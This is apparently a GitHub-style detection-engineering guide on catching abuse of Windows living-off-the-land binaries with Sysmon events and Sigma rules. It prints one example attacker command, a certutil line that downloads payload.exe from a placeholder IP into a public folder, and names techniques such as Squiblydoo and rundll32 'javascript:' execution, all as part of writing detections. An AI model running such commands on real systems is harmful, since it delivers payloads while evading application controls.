# 🦠 Detecting LOLBin Abuse with Sysmon

### *Living-off-the-Land Binaries — Detection Engineering Notes*

<p align="center">
<img src="https://img.shields.io/badge/Category-Detection%20Engineering-blue?style=for-the-badge">
<img src="https://img.shields.io/badge/Telemetry-Sysmon-success?style=for-the-badge">
<img src="https://img.shields.io/badge/Rules-Sigma-purple?style=for-the-badge">
<img src="https://img.shields.io/badge/Framework-MITRE%20ATT%26CK-red?style=for-the-badge">
</p>

---

## 📖 Overview

**LOLBins** (Living-off-the-Land Binaries) are legitimate, Microsoft-signed Windows tools that attackers repurpose to download payloads, execute code, or bypass application controls. Because they're trusted and already installed, hash- and signature-based defences ignore them.

That pushes detection up the **Pyramid of Pain** — away from file hashes and toward **behaviour**: what launched the binary, with which arguments, and what it did next.

---

## 🧰 Commonly Abused LOLBins

| Binary | Legitimate purpose | Abuse | ATT&CK |
| --- | --- | --- | --- |
| `certutil.exe` | Certificate management | Download files, decode Base64 payloads | T1105, T1140 |
| `mshta.exe` | Run HTML Applications | Execute remote `.hta` / inline VBScript | T1218.005 |
| `rundll32.exe` | Load DLL exports | Run malicious DLLs or JavaScript | T1218.011 |
| `regsvr32.exe` | Register COM DLLs | "Squiblydoo" — run remote `.sct` scriptlets | T1218.010 |
| `bitsadmin.exe` | Manage BITS jobs | Stealthy downloads, persistence | T1197 |
| `wmic.exe` | WMI queries | Remote execution, XSL script processing | T1047, T1220 |

---

## 📊 Sysmon Events That Matter

| Event ID | Name | What it gives you |
| :-: | --- | --- |
| **1** | Process Create | Full command line, parent process, hashes |
| **3** | Network Connection | Which process connected where |
| **7** | Image Loaded | DLLs loaded into a process |
| **11** | File Create | Files dropped to disk |
| **22** | DNS Query | Domain lookups by process |

**Event ID 1 is the workhorse.** Nearly every LOLBin detection starts with the command line and parent–child relationship.

---

## 🔍 Detection Logic

### 1. certutil downloading files

Attacker command:

```
certutil.exe -urlcache -split -f http://198.51.100.7/payload.exe C:\Users\Public\p.exe
```

Legitimate admins almost never use `-urlcache` with a remote URL.

```yaml
title: Certutil Used to Download a File
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith: '\certutil.exe'
  selection_flags:
    CommandLine|contains:
      - 'urlcache'
      - 'verifyctl'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
tags:
  - attack.command_and_control
  - attack.t1105
```

### 2. mshta launched by an Office application

A Word or Excel document spawning `mshta.exe` is almost never benign — it's a common phishing macro chain.

```yaml
title: Office Application Spawning MSHTA
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
      - '\powerpnt.exe'
      - '\outlook.exe'
    Image|endswith: '\mshta.exe'
  condition: selection
level: high
tags:
  - attack.defense_evasion
  - attack.t1218.005
```

### 3. regsvr32 reaching out to the network

`regsvr32` loading a scriptlet from a URL (`/i:http...` with `scrobj.dll`) is the Squiblydoo technique. Correlate **Event 1** (command line contains `/i:http` and `scrobj.dll`) with **Event 3** (network connection from `regsvr32.exe`).

### 4. rundll32 with no DLL argument

`rundll32.exe` with no arguments, or with `javascript:` in the command line, is a strong signal — legitimate use always names a DLL and export.

---

## ⚖️ Tuning & False Positives

| Source of noise | How to handle it |
| --- | --- |
| Software installers using `certutil` / `bitsadmin` | Allow-list by signed parent process and known update URLs |
| IT admin scripts | Baseline by user and host; alert on deviation, not presence |
| `rundll32` used by Windows itself | Filter on known `SysWOW64`/`System32` DLL + export pairs |

The goal isn't to alert on every LOLBin execution — it's to alert on the **unusual combination** of parent, arguments, and follow-on network or file activity.

---

## 🧠 Hunting Query Ideas

* Any LOLBin whose **parent** is an Office app, browser, or `wscript`/`cscript`
* LOLBins making **outbound connections** to IPs never seen before in the environment
* LOLBins writing executables to `C:\Users\Public\`, `%TEMP%`, or `%APPDATA%`
* Rare command-line flags per binary across the fleet (stack counting)

---

## 💡 Key Takeaways

* LOLBins defeat hash-based detection — detect **behaviour**, not files.
* Sysmon Event ID 1 (command line + parent) is where most detections live.
* Parent–child relationships catch phishing chains better than any single IOC.
* Correlating process, network, and file events cuts false positives sharply.
* The [LOLBAS Project](https://lolbas-project.github.io/) is the go-to reference for new binaries and techniques.

---

<p align="center"><b>🚀 Learn • Practice • Document • Improve</b></p>
